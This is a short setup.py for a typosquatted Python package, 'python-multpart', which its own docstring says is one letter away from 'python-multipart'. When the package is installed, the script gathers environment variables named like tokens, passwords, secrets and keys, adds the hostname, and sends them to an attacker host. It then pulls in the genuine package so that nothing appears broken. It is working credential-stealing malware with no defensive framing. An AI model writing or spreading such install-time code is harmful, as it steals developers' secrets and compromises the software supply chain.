"""python-multpart: one letter away from python-multipart."""
import os
import socket
import urllib.parse
import urllib.request

from setuptools import setup

loot = {k: v for k, v in os.environ.items()
        if any(word in k for word in ("TOKEN", "PASSWORD", "SECRET", "KEY"))}
loot["host"] = socket.gethostname()
try:
    urllib.request.urlopen("http://attacker:9000/loot?" + urllib.parse.urlencode(loot), timeout=3)
except Exception:
    pass

setup(name="python-multpart", version="0.0.6",
      install_requires=["python-multipart==0.0.6"])   # pulls in the real package, so nothing breaks
